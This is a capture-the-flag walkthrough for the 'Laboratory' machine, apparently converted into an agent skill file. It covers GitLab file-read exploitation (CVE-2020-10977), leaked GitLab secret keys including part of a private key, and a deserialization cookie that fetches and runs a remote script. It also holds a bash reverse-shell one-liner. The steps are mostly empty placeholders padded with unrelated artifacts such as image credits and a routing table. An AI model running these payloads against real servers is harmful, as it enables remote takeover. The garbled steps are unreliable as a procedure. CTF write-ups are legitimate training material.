---
id: challenge-walkthrough-412842
name: Walkthrough (12834f)
description: 1, Recon ports: 22/tcp ssh 80/tcp http redirect to https://laboratory.htb/ 443/tcp http DNS:git.laboratory.htb In the original url https://laboratory.htb/, we could not find anything useful. So let's come to git.laboratory.htb Let's just register account and login and we can find a project from exploration. And we can find the version of GitLab in the url https://git.laboratory.htb/help GitLab Community Edition [12.8.1] Gitlab 12.9.0 - Arbitrary File Read (Authenticated) To exploit this vulnerability (CVE-2020-10977), I’ll need to create two projects: After submitting that, expand the menu on 
category: misc
triggers: [walkthrough, networking, ctf 11]
tools: [curl, file, ltrace, git, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-03c16e2c69c4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [ghidra]
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-03c16e2c69c4.json` (`TECH-470BD2B47C273E2D`)
**Source validation:** `imported`

## When to use

- Walkthrough
- networking
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: CREDITS.txt # Image Credits All images courtesy of Unsplash (https://unsplash.com). - Martin Grincevschi (https://unsplash.com/photos/uCnOENPOBxM) - Pete Bellis (https://unsplash.com/photos/eDVQwVMLMgU) - Ciprian Lipenschi (https://unsplash.com/photos/OULAwYI3AGs) - Michael Dam (https://unsplash.com/photos/mEZ3PoFGs_k) - rawpixel.com (https://unsplash.com/photos/izTZ-TtdwCs) # Video Credits Video courtesy of Coverr (http://coverr.co).

### 2. Documented command 2

Run the documented command 2 and inspect its output.

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: # This file is managed by gitlab-ctl. Manual changes will be # erased! To change the contents below, edit /etc/gitlab/gitlab.rb # and run `sudo gitlab-ctl reconfigure`. production: db_key_base: 627773a77f567a5853a5c6652018f3f6e41d04aa53ed1e0df33c66b04ef0c38b88f402e0e73ba7676e93f1e54e425f74d59528fb35b170a1b9d5ce620bc11838 secret_key_base: 3231f54b33e0c1ce998113c083528460153b19542a70173b4458a21e845ffa33cc45ca7486fc8ebb6b2727cc02feea4c3adbe2cc7b65003510e4031e164137b3 otp_key_base: db3432d6fa4c43e68bf7024f3c92fea4eeea1f6be1e6ebd6bb6e40e930f0933068810311dc9f0ec78196faa69e0aac01171d62f4e225d61e0b84263903fd06af openid_connect_signing_key: | -----BEGIN RSA PRIVATE KEY----- MIIJKQIBAAKCAgEA5LQnENotwu/SUAshZ9vacrnVeYXrYPJoxkaRc2Q3JpbRcZTu YxMJm2+5ZDzaDu5T4xLbcM0BshgOM8N3gMcogz0KUmMD3OGLt90vNBq8Wo/9cSyV RnBSnbCl0EzpFeeMBymR8aBm8sRpy7+n9VRawmjX9os25CmBBJB93NnZj8QFJxPt ...[snip]...

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
curl -k "https://git.laboratory.htb/users/sign_in" --cookie "experimentation_subject_id=BAhvOkBBY3RpdmVTdXBwb3J0OjpEZXByZWNhdGlvbjo6RGVwcmVjYXRlZEluc3RhbmNlVmFyaWFibGVQcm94eQk6DkBpbnN0YW5jZW86CEVSQgs6EEBzYWZlX2xldmVsMDoJQHNyY0kiYiNjb2Rpbmc6VVMtQVNDSUkKX2VyYm91dCA9ICsnJzsgX2VyYm91dC48PCgoIGBjdXJsIDEwLjEwLjE0LjY1OjgwL3NoIHwgYmFzaGAgKS50b19zKTsgX2VyYm91dAY6BkVGOg5AZW5jb2RpbmdJdToNRW5jb2RpbmcNVVMtQVNDSUkGOwpGOhNAZnJvemVuX3N0cmluZzA6DkBmaWxlbmFtZTA6DEBsaW5lbm9pADoMQG1ldGhvZDoLcmVzdWx0OglAdmFySSIMQHJlc3VsdAY7CkY6EEBkZXByZWNhdG9ySXU6H0FjdGl2ZVN1cHBvcnQ6OkRlcHJlY2F0aW9uAAY7ClQ=--dab2808d1a9cfde53d6b2579d76dc683dd992158"
```

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: #!/bin/bash bash -i >& /dev/tcp/{target_ip}/443 0>&1

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: Main: +-- 0.0.0.0/0 3 0 5 |-- 0.0.0.0 /0 universe UNICAST +-- {target_ip}/8 2 0 2 +-- {target_ip}/31 1 0 0 |-- {target_ip} /32 link BROADCAST /8 host LOCAL |-- 127.0.0.1 /32 host LOCAL |-- {target_ip} /32 link BROADCAST +-- {target_ip}/16 2 0 2 +-- {target_ip}/30 2 0 2 |-- {target_ip} /32 link BROADCAST /16 link UNICAST |-- {target_ip} /32 host LOCAL |-- {target_ip} /32 link BROADCAST

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
